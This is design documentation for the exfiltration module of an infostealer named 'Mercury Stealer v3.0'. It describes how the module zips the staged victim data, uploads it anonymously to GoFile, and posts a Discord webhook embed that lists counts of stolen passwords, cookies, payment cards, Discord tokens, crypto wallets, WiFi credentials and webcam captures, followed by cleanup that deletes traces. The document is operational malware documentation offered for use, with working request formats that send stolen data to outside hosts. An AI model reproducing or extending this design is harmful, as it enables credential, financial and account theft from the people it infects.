# Exfiltration

The project uses two outputs: **GoFile** (full payload) and **Discord** (summary + link
or attachment).

---

## 1. Packaging (ZIP)

`Exfil::create_zip()`:

1. `enumerate_dir(staging_dir, "", sources)` walks the staging tree recursively and skips
   reparse points.
2. `write_zip()` writes one entry per file:
   - local header (`PK\x03\x04`), central directory (`PK\x01\x02`) and EOCD (`PK\x05\x06`);
   - CRC32 computed from a table (`init_crc32` / `calc_crc32`);
   - **deflate** (method 8, fixed Huffman) when it saves at least 8 bytes, otherwise
     **store** (method 0);
   - UTF-8 filename flag (`0x0800`);
   - DOS modification time/date;
   - empty files are included; files up to 256 MB are read (per file, streamed one at a
     time into the ZIP); entries over 65 535 and offsets over 4 GB abort the archive.
3. The ZIP path is `%TEMP%\sk_<8 hex>.zip`.

`deflate.hpp` implements a single-block fixed-Huffman stream with a 32 KiB window,
hash-chain match finder (max 258-byte matches), and no external dependencies. It was
verified against Python's `zipfile`/`zlib` (content, CRC and decompression).

Limitations: no ZIP64, no password, no archive encryption.

---

## 2. GoFile

### 2.1 Server selection

```
GET https://api.gofile.io/servers
```

The code accepts either response shape:

- old flat shape containing `"server":"<name>"`;
- new nested shape with a `servers` array containing `name`.

If none is found, `store1` is used as a fallback. The request is retried up to 3 times.

### 2.2 Upload

```
POST https://<server>.gofile.io/uploadFile
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary<rand>

--<boundary>
Content-Disposition: form-data; name="file"; filename="data.zip"
Content-Type: application/zip

<ZIP bytes>
--<boundary>--
```

The body is assembled in memory and sent with a 60 s timeout; two upload attempts are
made. HTTP status and response body are checked.

### 2.3 Response

`find_download_page()` looks for `"downloadPage":"` and also parses the JSON for a
`downloadPage` value (old/new shapes). That URL becomes the **Download** field in the
embed.

> **Note:** this still targets the GoFile **v1** flow. The current API may require an
> account token, `X-Website-Token` and cookies; anonymous upload via `/servers` +
> `/uploadFile` may return an error or be discontinued. If the upload fails, the Discord
> fallback attaches the ZIP when it fits (≤ 8 MB). See
> [`SECURITY.md`](SECURITY.md#security-and-limitations).

---

## 3. Discord

### 3.1 Request

```
POST https://discord.com<webhook-path>
Content-Type: application/json
```

or, for the attachment fallback:

```
POST https://discord.com<webhook-path>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary<rand>
```

The `path` is obtained by trimming the webhook URL from `discord.com` onward. Requests
are retried twice (1.5 s apart) and checked for a 2xx response. All user-controlled
values in the embed are JSON-escaped.

### 3.2 Embed structure

```json
{
  "username": "Mercury Stealer v3.0",
  "embeds": [{
    "title": "***Mercury Stealer***",
    "description": "***Mercury Stealer Full Info***",
    "url": "https://github.com/mercury/stealer",
    "color": 0,
    "thumbnail": { "url": "https://i.ibb.co/LhbZQN99/....jpg" },
    "fields": [
      { "name": "Hostname",        "value": "``<host>``",     "inline": true },
      { "name": "Username",        "value": "``<user>``",     "inline": true },
      { "name": "Screenshot",      "value": "``Yes/No``",     "inline": true },
      { "name": "Passwords",       "value": "``<n>``",        "inline": true },
      { "name": "Cookies",         "value": "``<n>``",        "inline": true },
      { "name": "Cards",           "value": "``<n>``",        "inline": true },
      { "name": "Addresses",       "value": "``<n>``",        "inline": true },
      { "name": "History",         "value": "``<n>``",        "inline": true },
      { "name": "Discord Tokens",  "value": "``<n>``",        "inline": true },
      { "name": "WiFi",            "value": "``<n>``",        "inline": true },
      { "name": "Wallets",         "value": "``<n>``",        "inline": true },
      { "name": "Games",           "value": "``<n>``",        "inline": true },
      { "name": "Sessions",        "value": "``<n>``",        "inline": true },
      { "name": "Clipboard",       "value": "``Yes/No``",     "inline": true },
      { "name": "Growtopia",       "value": "``Yes/No``",     "inline": true },
      { "name": "Webcam",          "value": "``Yes/No``",     "inline": true },
      { "name": "Sysinfo",         "value": "``Yes/No``",     "inline": true },
      { "name": "Files",           "value": "``<n>``",        "inline": true },
      { "name": "Download", "value": "[Download ZIP](<url>)", "inline": false }
    ],
    "footer": { "text": "Mercury Stealer v3.0 | https://github.com/mercury/stealer" }
  }]
}
```

`Download` is included only when GoFile returned a URL.

### 3.3 How the counters are obtained

| Field | Source | Method |
|-------|--------|--------|
| Passwords | `creds.txt` | sums `[Passwords - N found]` headers |
| Cookies | `cookies.txt` | same |
| Cards | `cards.txt` | same |
| Addresses | `addresses.txt` | same |
| History | `history.txt` | same |
| Discord Tokens | `data.discord_accounts` | parses `Discord Accounts (N)` |
| WiFi | `wifi.txt` | counts `--- ` entries after `WiFi Networks Found` |
| Wallets / Games | in-memory strings | `count_lines` |
| Sessions | `data.session_apps` | presence of `=== Service ===` markers (including Roblox) |
| Screenshot | `screenshot.jpg` or `.bmp` | file existence |
| Growtopia | `Growtopia\save.dat` | file existence |
| Webcam | `data.has_webcam` | capture flag |
| Clipboard | `data.has_clipboard` | explicit capture flag |
| Sysinfo | `netstat.txt` | file existence |
| Files | `data.interesting_files_count` | counter from the collector |

### 3.4 Fallback

If GoFile fails (`gofile_url` empty) and the ZIP is at most 8 MB, the webhook is sent as
`multipart/form-data` with two parts:

- `payload_json` — the embed JSON;
- `files[0]` — `data.zip` (`application/zip`).

If the attachment attempt fails (or the ZIP is larger than 8 MB), the embed alone is sent
without a download link. In v3.0 the fallback no longer ignores `zip_path`.

---

## 4. Post-execution cleanup

At the end of `WinMain` (success or ZIP failure):

1. `delete_path(st.zip_path)` — removes the ZIP.
2. `delete_path(st.staging_dir)` — removes the staging directory and everything under it.
3. `block_task_manager(false)` — re-enables Task Manager if it was blocked.
4. `CloseHandle(mutex)` — releases the single-instance mutex.

Chromelevator temp exe/output, Wi-Fi export dirs and command capture buffers are removed
by their collectors. There is no Desktop log in v3.0. A hard crash can still leave
`%TEMP%\sd_*`.

---

## 5. Dependency order

```
collect_all() ──► staging (texts and copies)
       │
start_browser_bypass() ──► creds/cookies/cards/addresses/history + raw copy
       │
collect_sessions() ──► uses cookies.txt and staging artifacts
       │
create_zip() ──► staging ZIP (store/deflate)
       │
upload_gofile() ──► URL (retries)
       │
send_discord_webhook() ──► embed (or attach ZIP when GoFile failed)
       │
cleanup() ──► delete ZIP and staging
```
